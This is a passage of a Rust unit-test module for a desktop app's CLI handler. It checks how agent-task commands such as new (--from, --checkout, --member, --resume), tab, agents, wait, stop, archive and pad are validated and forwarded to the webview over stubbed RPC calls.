        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let reply = handle(&req(new_cmd("api/shiny", None), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].1["projectId"], "p2");
        assert_eq!(calls[0].1["name"], "shiny");
        drop(calls);
        // An explicit --project keeps a slash-name LITERAL: the escape
        // hatch when a task name's prefix collides with a project name.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw2" })));
        let reply = handle(&req(new_cmd("api/shiny", Some("web")), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].1["projectId"], "p1");
        assert_eq!(calls[0].1["name"], "api/shiny");
        drop(calls);
        // A prefix that is NOT a project stays part of the name and
        // resolution falls through to cwd.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw3" })));
        let mut cmd = new_cmd("feat/shiny", None);
        if let Command::New { cwd, .. } = &mut cmd {
            *cwd = Some("/repo/web/src".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].1["projectId"], "p1");
        assert_eq!(calls[0].1["name"], "feat/shiny");
    }

    #[test]
    fn new_forces_main_mode_semantics_for_non_git_projects() {
        let mut host = StubHost::default();
        host.projects[0].non_git = true;
        // Explicit --worktree on a plain folder: impossible, clean error.
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { mode, .. } = &mut cmd {
            *mode = Some("worktree".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("non-git"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
        // Unspecified mode is fine: the webview handler falls back to
        // the main checkout, like the GUI.
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let reply = handle(&req(new_cmd("shiny", Some("web")), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
    }

    // ── new --from / --resume: attach existing work (GH #169) ────────

    /// `new --from` with no name and no --project: the shape the issue's
    /// automation script sends.
    fn import_cmd(from: &str, resume: Option<&str>) -> Command {
        let mut cmd = new_cmd("", None);
        if let Command::New { from: f, resume: r, agent, .. } = &mut cmd {
            *f = Some(from.into());
            *r = resume.map(str::to_string);
            *agent = Some("claude".into());
        }
        cmd
    }

    #[test]
    fn new_from_resolves_the_project_from_the_worktrees_repo() {
        // The worktree lives OUTSIDE every registered root, so cwd-style
        // resolution can't name it; the repo it belongs to must.
        let mut host = StubHost::default();
        host.repo_trees = vec!["/repo/web".into(), "/elsewhere/poll-linear".into()];
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let reply = handle(&req(import_cmd("/elsewhere/poll-linear", Some("SESSION-X")), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (method, params) = &calls[0];
        assert_eq!(method, "new_task");
        assert_eq!(params["projectId"], "p1");
        assert_eq!(params["from"], "/elsewhere/poll-linear");
        assert_eq!(params["resume"], "SESSION-X");
        // Empty name goes through: the webview derives it from the branch.
        assert_eq!(params["name"], "");
    }

    #[test]
    fn new_from_in_an_unregistered_repo_offers_registration() {
        // Same contract as plain `new` in an unknown repo: the CLI's TTY
        // register-and-retry path keys on this exact error shape.
        let mut host = StubHost::default();
        host.repo_trees = vec!["/repo/unknown".into(), "/elsewhere/wt".into()];
        let err = handle(&req(import_cmd("/elsewhere/wt", None), Some("tok")), &host)
            .error
            .unwrap();
        assert_eq!(err.code, ErrorCode::UnregisteredProject);
        assert_eq!(err.data.unwrap()["root"], "/repo/unknown");
    }

    #[test]
    fn new_from_a_non_worktree_path_is_refused() {
        let host = StubHost::default(); // repo_trees empty = not a worktree
        let err = handle(&req(import_cmd("/elsewhere/plain-dir", None), Some("tok")), &host)
            .error
            .unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("not a git worktree"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn new_import_shape_guards_fire_before_any_rpc() {
        let host = StubHost::default();
        // from + an explicit mode.
        let mut cmd = import_cmd("/elsewhere/wt", None);
        if let Command::New { mode, .. } = &mut cmd {
            *mode = Some("worktree".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    // ── new --checkout: an existing branch into a new worktree ───────

    fn checkout_cmd(branch: &str) -> Command {
        let mut cmd = new_cmd("", Some("web"));
        if let Command::New { checkout, .. } = &mut cmd {
            *checkout = Some(branch.into());
        }
        cmd
    }

    #[test]
    fn new_checkout_forwards_the_branch_and_lets_the_name_be_derived() {
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let reply = handle(&req(checkout_cmd(" origin/alice/fix "), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = &calls[0];
        assert_eq!(params["checkout"], "origin/alice/fix");
        // Empty name goes through: the webview derives it from the branch.
        assert_eq!(params["name"], "");
    }

    #[test]
    fn new_checkout_shape_guards_fire_before_any_rpc() {
        let host = StubHost::default();
        // checkout + the main checkout, checkout + from, and a blank branch.
        let mut main = checkout_cmd("alice/fix");
        if let Command::New { mode, .. } = &mut main {
            *mode = Some("main".into());
        }
        let mut from = checkout_cmd("alice/fix");
        if let Command::New { from, .. } = &mut from {
            *from = Some("/elsewhere/wt".into());
        }
        for cmd in [main, from, checkout_cmd("  ")] {
            let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
            assert_eq!(err.code, ErrorCode::BadRequest, "{}", err.message);
        }
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn new_checkout_on_a_non_git_project_is_refused() {
        let mut host = StubHost::default();
        host.projects[0].non_git = true;
        let err = handle(&req(checkout_cmd("alice/fix"), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("non-git"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn new_resume_without_from_creates_and_forwards_the_seed() {
        // GH #169 follow-up: --resume is legal on a plain create too (the
        // main-checkout and fresh-worktree paths seed exactly like import).
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { resume, agent, .. } = &mut cmd {
            *resume = Some("SESSION-X".into());
            *agent = Some("claude".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = &calls[0];
        assert_eq!(params["resume"], "SESSION-X");
        assert_eq!(params["from"], serde_json::Value::Null);
    }

    #[test]
    fn new_resume_needs_an_id_resume_capable_agent() {
        // codex is cwd-resume only (agent_meta gives id_resume to claude
        // alone); a seeded id the spawn would ignore must refuse loudly,
        // naming the agents that would work.
        let mut host = StubHost::default();
        host.repo_trees = vec!["/repo/web".into(), "/elsewhere/poll-linear".into()];
        let mut cmd = import_cmd("/elsewhere/wt", Some("SESSION-X"));
        if let Command::New { agent, .. } = &mut cmd {
            *agent = Some("codex".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("claude"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn new_from_refusals_keep_their_typed_codes_over_the_wire() {
        // The webview classifies Rust's import refusals with the
        // `cli_new:` sentinel; a re-adopt must come back Conflict, not a
        // generic Internal (GH #169 review). Unprefixed errors keep the
        // Internal wrap.
        let mut host = StubHost::default();
        host.repo_trees = vec!["/repo/web".into(), "/elsewhere/wt".into()];
        host.script_rpc(
            "new_task",
            Err("cli_new:conflict: this worktree is already open as a task".into()),
        );
        let err = handle(&req(import_cmd("/elsewhere/wt", None), Some("tok")), &host)
            .error
            .unwrap();
        assert_eq!(err.code, ErrorCode::Conflict);
        assert_eq!(err.message, "this worktree is already open as a task");

        host.script_rpc("new_task", Err("the webview exploded".into()));
        let err = handle(&req(import_cmd("/elsewhere/wt", None), Some("tok")), &host)
            .error
            .unwrap();
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("could not create the task"), "{}", err.message);
    }

    // ── new --member: a multi-repo task's members (v24) ──────────────

    /// The stub plus a multi-repo project "mono" with members api, Web and
    /// a plain-folder docs; `non_git_host` makes its host a plain folder.
    fn multi_host(non_git_host: bool) -> StubHost {
        let mut host = StubHost::default();
        let mut mono = project("p3", "mono", "/repo/mono");
        mono.project_type = crate::ProjectType::Multi;
        mono.non_git = non_git_host;
        mono.members = [("api", "/src/api", false), ("Web", "/src/web", false), ("docs", "/src/docs", true)]
            .into_iter()
            .map(|(name, root, non_git)| crate::ProjectMember {
                name: name.into(),
                root_path: root.into(),
                non_git,
                ..Default::default()
            })
            .collect();
        host.projects.push(mono);
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        host
    }

    fn member_cmd(name: &str, members: &[&str]) -> Command {
        let mut cmd = new_cmd(name, Some("mono"));
        if let Command::New { members: m, .. } = &mut cmd {
            *m = members.iter().map(|s| s.to_string()).collect();
        }
        cmd
    }

    /// The `new_task` params a successful create sent.
    fn sent(host: &StubHost, cmd: Command) -> serde_json::Value {
        let reply = handle(&req(cmd, Some("tok")), host);
        assert!(reply.ok, "{reply:?}");
        host.rpc_calls.lock().unwrap().last().unwrap().1.clone()
    }

    #[test]
    fn new_members_forward_root_paths_in_project_order_as_a_worktree_task() {
        let host = multi_host(false);
        // Typed order, case and repeats change nothing: project order, once each.
        let params = sent(&host, member_cmd("t1", &["docs", "API", "api"]));
        assert_eq!(params["projectId"], "p3");
        // The plain-folder member is linked, decided from the disk read.
        assert_eq!(
            params["members"],
            serde_json::json!([
                { "root_path": "/src/api", "mode": "worktree" },
                { "root_path": "/src/docs", "mode": "repo_root" },
            ])
        );
        // Members mean worktrees, never the GUI's remembered mode.
        assert_eq!(params["mode"], "worktree");
        let params = sent(&host, member_cmd("t2", &["WEB", " web "]));
        assert_eq!(params["members"], serde_json::json!([{ "root_path": "/src/web", "mode": "worktree" }]));
        // No members: the pre-v24 params, mode left to the webview.
        let params = sent(&host, new_cmd("t3", Some("mono")));
        assert!(params["members"].is_null(), "{params}");
        assert!(params["mode"].is_null(), "{params}");
    }

    #[test]
    fn new_members_with_main_link_the_named_checkouts() {
        let host = multi_host(false);
        let mut cmd = member_cmd("t1", &["api"]);
        if let Command::New { mode, .. } = &mut cmd {
            *mode = Some("main".into());
        }
        let params = sent(&host, cmd);
        assert_eq!(params["mode"], "main");
        assert_eq!(params["members"], serde_json::json!([{ "root_path": "/src/api", "mode": "repo_root" }]));
    }

    #[test]
    fn new_members_on_a_plain_folder_host_still_worktree() {
        // The host folder has no git, but its members do: the dialog's
        // `canWorktree` holds for a multi project, so no main-checkout pin.
        let host = multi_host(true);
        let params = sent(&host, member_cmd("t1", &["api"]));
        assert_eq!(params["mode"], "worktree");
        let mut cmd = member_cmd("t2", &["api"]);
        if let Command::New { mode, .. } = &mut cmd {
            *mode = Some("worktree".into());
        }
        assert_eq!(sent(&host, cmd)["mode"], "worktree", "an explicit worktree is not refused");
        // Without members the plain-folder pin is unchanged.
        let params = sent(&host, new_cmd("t3", Some("mono")));
        assert_eq!(params["mode"], "main");
        assert!(params["members"].is_null(), "{params}");
    }

    #[test]
    fn new_member_refusals_fire_before_any_rpc() {
        let mut host = multi_host(false);
        let mut infra = project("p4", "infra", "/repo/infra");
        infra.project_type = crate::ProjectType::Multi;
        host.projects.push(infra);
        // An unknown name, among good ones: named, with the members to pick from.
        let err = handle(&req(member_cmd("t1", &["api", "billing"]), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("\"billing\""), "{}", err.message);
        assert!(err.message.contains("api, Web, docs"), "{}", err.message);
        // A single-repo project has no members to name: the refusal names the
        // projects that do, or says there are none.
        let on_web = || {
            let mut cmd = member_cmd("t1", &["api"]);
            if let Command::New { project, .. } = &mut cmd {
                *project = Some("web".into());
            }
            cmd
        };
        let err = handle(&req(on_web(), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert_eq!(
            err.message,
            "project \"web\" is not a multi-repo project; --member needs one (multi-repo projects: mono, infra)"
        );
        let err = handle(&req(on_web(), Some("tok")), &StubHost::default()).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert_eq!(
            err.message,
            "project \"web\" is not a multi-repo project; --member needs one (no multi-repo project is registered)"
        );
        // The multi create has no adopt, existing-branch, review or resume path.
        let shapes: [fn(&mut Command); 4] = [
            |c| if let Command::New { from, .. } = c { *from = Some("/elsewhere/wt".into()) },
            |c| if let Command::New { checkout, .. } = c { *checkout = Some("alice/fix".into()) },
            |c| if let Command::New { pr, .. } = c { *pr = Some(7) },
            |c| if let Command::New { resume, agent, .. } = c {
                *resume = Some("SESSION-X".into());
                *agent = Some("claude".into());
            },
        ];
        for shape in shapes {
            let mut cmd = member_cmd("t1", &["api"]);
            shape(&mut cmd);
            let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
            assert_eq!(err.code, ErrorCode::BadRequest, "{}", err.message);
        }
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    // ── tab / agents (GH #138) ───────────────────────────────────────

    fn tab_cmd(task: &str, kind: proto::TabKind) -> Command {
        Command::Tab {
            agent_args: Vec::new(),
            task: Some(task.into()),
            project: None,
            kind,
            prompt: None,
            prompt_ref: None,
            wait: false,
            timeout_ms: None,
            resume: None,
            title: None,
            cwd: None,
        }
    }

    #[test]
    fn tab_sends_the_kind_strings_the_webview_switches_on() {
        // These four literals are a CONTRACT with newTabHandler's switch in
        // src/lib/cliRpc.ts. A typo here does not fail to compile on either
        // side; it fails at runtime with "unknown tab kind" after the app has
        // already launched. Pin every arm.
        let cases: Vec<(proto::TabKind, &str, Option<&str>)> = vec![
            (proto::TabKind::Default, "default", None),
            (proto::TabKind::Shell, "shell", None),
            (proto::TabKind::Agent { id: "codex".into() }, "agent", Some("codex")),
            (proto::TabKind::Terminal { id: "btop".into() }, "terminal", Some("btop")),
        ];
        for (kind, want_kind, want_id) in cases {
            let host = StubHost::default();
            host.script_rpc(
                "new_tab",
                Ok(serde_json::json!({ "tabId": "t1", "cli": "codex", "title": "Codex" })),
            );
            let reply = handle(&req(tab_cmd("solo", kind), Some("tok")), &host);
            assert!(reply.ok, "{want_kind}: {reply:?}");
            let calls = host.rpc_calls.lock().unwrap();
            assert_eq!(calls[0].0, "new_tab");
            assert_eq!(calls[0].1["kind"], want_kind);
            assert_eq!(calls[0].1["taskId"], "w3");
            match want_id {
                Some(id) => assert_eq!(calls[0].1["id"], id, "{want_kind}"),
                None => assert!(calls[0].1["id"].is_null(), "{want_kind}"),
            }
        }
    }

    #[test]
    fn tab_arguments_are_forwarded_and_echoed_without_mutating_task_defaults() {
        let host = StubHost::default();
        host.script_rpc("new_tab", Ok(serde_json::json!({"tabId":"t1", "cli":"codex", "title":"Codex"})));
        let mut command = tab_cmd("solo", proto::TabKind::Agent { id: "codex".into() });
        let args = vec!["-c".to_string(), "model_reasoning_effort=\"high\"".to_string(), "--model".to_string(), "worker".to_string()];
        if let Command::Tab { agent_args, .. } = &mut command { *agent_args = args.clone(); }
        let reply = handle(&req(command, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Tab(data)) = reply.data else { panic!("not tab") };
        assert_eq!(data.agent_args, args);
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1["agentArgs"], serde_json::json!(args));
        assert!(host.tasks.iter().all(|t| t.agent_args.is_empty()));
    }

    #[test]
    fn tab_arguments_refuse_implicit_or_non_agent_kinds_before_rpc() {
        for kind in [proto::TabKind::Default, proto::TabKind::Shell, proto::TabKind::Terminal { id: "term".into() }] {
            let host = StubHost::default();
            let mut command = tab_cmd("solo", kind);
            if let Command::Tab { agent_args, .. } = &mut command { *agent_args = vec!["--model".into(), "worker".into()]; }
            let reply = handle(&req(command, Some("tok")), &host);
            assert!(!reply.ok);
            assert!(host.rpc_calls.lock().unwrap().is_empty());
        }
    }

    #[test]
    fn tab_resolves_the_task_before_touching_the_webview() {
        // An ambiguous or unknown name must fail here, not open something.
        let host = StubHost::default();
        // "fix-auth" exists in BOTH fixture projects.
        let err = handle(&req(tab_cmd("fix-auth", proto::TabKind::Shell), Some("tok")), &host)
            .error
            .expect("ambiguous name should error");
        assert_eq!(err.code, ErrorCode::Ambiguous);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "must not spawn a tab");

        let host = StubHost::default();
        let err = handle(&req(tab_cmd("nope", proto::TabKind::Shell), Some("tok")), &host)
            .error
            .expect("unknown name should error");
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn tab_rejects_a_reply_with_no_tab_id() {
        // The tab id is what part 2's --tab resolves against, so a webview
        // that answers without one is a bug, not a success.
        let host = StubHost::default();
        host.script_rpc("new_tab", Ok(serde_json::json!({ "cli": "claude", "title": "Claude" })));
        let err = handle(&req(tab_cmd("solo", proto::TabKind::Shell), Some("tok")), &host)
            .error
            .expect("empty tabId should error");
        assert_eq!(err.code, ErrorCode::Internal);
    }

    #[test]
    fn tab_passes_the_webview_refusal_through() {
        // The webview owns "is this agent usable", and its message names the
        // alternatives. Flattening it would strip the only useful part.
        let host = StubHost::default();
        host.script_rpc(
            "new_tab",
            Err("unknown agent: gemni. Available: claude, codex (see `termic agents`)".into()),
        );
        let err = handle(
            &req(tab_cmd("solo", proto::TabKind::Agent { id: "gemni".into() }), Some("tok")),
            &host,
        )
        .error
        .expect("refusal should error");
        assert!(err.message.contains("Available: claude, codex"), "{}", err.message);
    }

    #[test]
    fn agents_parses_the_registry_reply_and_needs_a_token() {
        let host = StubHost::default();
        host.script_rpc(
            "list_agents",
            Ok(serde_json::json!({ "agents": [
                { "id": "claude", "kind": "agent",
                  "enabled": true, "installed": true, "usable": true },
                // installed: null is the "not detected yet" case, distinct
                // from false; it must survive the round trip.
                { "id": "btop", "kind": "terminal",
                  "enabled": false, "installed": null, "usable": false },
            ]})),
        );
        let reply = handle(&req(Command::Agents, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Agents(d)) = reply.data else { panic!("{reply:?}") };
        assert_eq!(d.agents.len(), 2);
        assert_eq!(d.agents[0].id, "claude");
        assert_eq!(d.agents[0].installed, Some(true));
        assert_eq!(d.agents[1].installed, None);
        assert!(!d.agents[1].enabled);
        assert!(!d.agents[1].usable);

        // Both verbs sit behind auth_gate; neither joins hello/raise.
        let host = StubHost::default();
        assert_eq!(
            handle(&req(Command::Agents, None), &host).error.unwrap().code,
            ErrorCode::Auth,
        );
        assert_eq!(
            handle(&req(tab_cmd("solo", proto::TabKind::Shell), None), &host).error.unwrap().code,
            ErrorCode::Auth,
        );
    }

    #[test]
    fn new_wait_confirms_delivery_then_settles() {
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, wait, .. } = &mut cmd {
            *prompt = Some("fix it".into());
            *wait = true;
        }
        let request = req(cmd, Some("tok"));
        std::thread::scope(|scope| {
            let handle_thread = scope.spawn(|| {
                let mut sink = VecSink::default();
                let reply = handle_request(&request, &host, &mut sink);
                (reply, sink)
            });
            // Wait for the webview call, then play the app's part:
            // confirm delivery, run a turn, settle.
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "new_task")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            host.push_states(&[(
                "nw1",
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            std::thread::sleep(Duration::from_millis(50));
            host.push_states(&[(
                "nw1",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let (reply, sink) = handle_thread.join().unwrap();
            let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
            let wait = n.wait.expect("wait result");
            assert_eq!(wait.outcome, WaitOutcome::Done);
            assert_eq!(wait.state.as_deref(), Some("done"));
            let kinds: Vec<&str> = sink.events.iter().map(|e| e.event.as_str()).collect();
            assert!(kinds.contains(&"created"), "{kinds:?}");
            assert!(kinds.contains(&"prompt_delivered"), "{kinds:?}");
            assert!(kinds.contains(&"state"), "{kinds:?}");
        });
    }

    #[test]
    fn new_wait_propagates_a_failed_delivery_reason() {
        // An explicit failure report (agent PTY died mid-injection)
        // must exit 9 WITH the webview's reason, not a generic line.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, wait, .. } = &mut cmd {
            *prompt = Some("fix it".into());
            *wait = true;
        }
        let request = req(cmd, Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "new_task")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Err("the agent PTY exited while the prompt was being typed".into()));
            let reply = t.join().unwrap();
            let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
            let wait = n.wait.expect("wait result");
            assert_eq!(wait.outcome, WaitOutcome::NotDelivered);
            assert!(wait.detail.as_deref().unwrap_or("").contains("PTY exited"), "{wait:?}");
        });
    }

    #[test]
    fn new_wait_idle_settle_grace_covers_a_classifier_miss() {
        // Delivered, but the turn's "working" edge never shows (title
        // classifier miss): after the idle grace the wait settles Done
        // instead of hanging to the timeout.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        host.push_states(&[(
            "nw1",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, wait, .. } = &mut cmd {
            *prompt = Some("fix it".into());
            *wait = true;
        }
        let request = req(cmd, Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "new_task")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            // Keep the cache fresh while idle (the push module would).
            for _ in 0..6 {
                std::thread::sleep(Duration::from_millis(60));
                host.push_states(&[(
                    "nw1",
                    TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
                )]);
            }
            let reply = t.join().unwrap();
            let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
            let wait = n.wait.expect("wait result");
            assert_eq!(wait.outcome, WaitOutcome::Done);
            assert_eq!(wait.state.as_deref(), Some("idle"));
        });
    }

    #[test]
    fn new_wait_timeout_wins_over_a_pending_delivery() {
        // --timeout shorter than the delivery window: expiry is exit 7
        // (timeout), not exit 9, and it must not wait the full delivery
        // budget first.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        host.push_states(&[(
            "nw1",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, wait, timeout_ms, .. } = &mut cmd {
            *prompt = Some("fix it".into());
            *wait = true;
            *timeout_ms = Some(120); // < DELIVERY_TIMEOUT (300ms in test)
        }
        let started = Instant::now();
        let reply = handle(&req(cmd, Some("tok")), &host);
        let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
        assert_eq!(n.wait.expect("wait result").outcome, WaitOutcome::Timeout);
        assert!(started.elapsed() < Duration::from_millis(290), "did not outlive the deadline");
    }

    #[test]
    fn new_wait_errors_when_the_agent_never_spawned_promptless() {
        // Promptless --wait on a task whose agent tab never got a PTY:
        // an idle dead task must not read as quiescent (false exit 0).
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": false })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { wait, .. } = &mut cmd {
            *wait = true;
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("never spawned"), "{}", err.message);
    }

    #[test]
    fn wait_survives_a_transient_empty_push() {
        // A webview reload can push an EMPTY map before loadAll
        // hydrates; a wait in flight must ride it out (the entry must
        // be CONTINUOUSLY absent for the grace window to fail).
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&req(wait_cmd("solo", None), Some("tok")), &host));
            std::thread::sleep(Duration::from_millis(60));
            host.push_states(&[]); // the reload's empty boot push
            std::thread::sleep(Duration::from_millis(60));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
            assert_eq!(w.result.outcome, WaitOutcome::Done);
        });
    }

    /// A desktop that has not opened a server's task holds no terminal for it:
    /// Stop goes to the server, and one out of reach is an error, not "stopped".
    #[test]
    fn stop_of_a_server_task_is_the_servers_and_fails_when_it_is_away() {
        let mut host = StubHost::default();
        for p in host.projects.iter_mut() {
            p.server = Some("away".into());
        }
        let reply = handle(&req(Command::Stop { task: "solo".into(), project: None }, Some("tok")), &host);
        assert_eq!(reply.error.expect("error").code, ErrorCode::Internal);
        assert!(host.ops.lock().unwrap().is_empty(), "nothing was stopped here either");
    }

    #[test]
    fn archive_rpc_failure_reports_after_the_kill() {
        // The kill is not undoable; a failed archive RPC must surface
        // as an error while the ops log shows the pinned order.
        let host = StubHost::default();
        host.script_rpc("archive_task", Err("webview exploded".into()));
        let reply = handle(
            &req(Command::Archive { task: "solo".into(), project: None }, Some("tok")),
            &host,
        );
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("archive failed"), "{}", err.message);
        assert_eq!(
            *host.ops.lock().unwrap(),
            vec!["detach:w3:archived", "kill:w3", "rpc:archive_task"]
        );
    }

    #[test]
    fn pad_verbs_resolve_the_task_and_route_the_op_to_the_webview() {
        let host = StubHost::default();
        host.script_rpc(
            "pad",
            Ok(serde_json::json!({ "pads": [{ "id": "p1", "title": "findings", "open": true }] })),
        );
        let reply = handle(
            &req(
                Command::PadWrite {
                    task: Some("solo".into()),
                    project: None,
                    scope: None,
                    pad: "findings".into(),
                    content: "more".into(),
                    append: true,
                    syntax: None,
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Pad(d)) = reply.data else { panic!("expected pad, got {reply:?}") };
        assert_eq!(d.task_id, "w3");
        assert_eq!(d.pads[0].id, "p1");
        assert!(d.content.is_none());
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].0, "pad");
        assert_eq!(calls[0].1["op"], "write");
        assert_eq!(calls[0].1["taskId"], "w3");
        assert_eq!(calls[0].1["pad"], "findings");
        assert_eq!(calls[0].1["append"], true);
    }

    #[test]
    fn pad_verbs_route_global_and_project_scopes() {
        let host = StubHost::default();
        host.script_rpc(
            "pad",
            Ok(serde_json::json!({ "pads": [{ "id": "g1", "title": "global-note", "open": false }] })),
        );
        // Global scope targets "global" without needing a task
        let reply = handle(
            &req(
                Command::PadList {
                    task: None,
                    project: None,
                    scope: Some("global".into()),
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Pad(d)) = reply.data else { panic!("expected pad, got {reply:?}") };
        assert_eq!(d.task_id, "global");

        // Project scope resolves to project_<id>
        host.script_rpc(
            "pad",
            Ok(serde_json::json!({ "pads": [{ "id": "p1", "title": "proj-note", "open": false }] })),
        );
        let reply_proj = handle(
            &req(
                Command::PadList {
                    task: None,
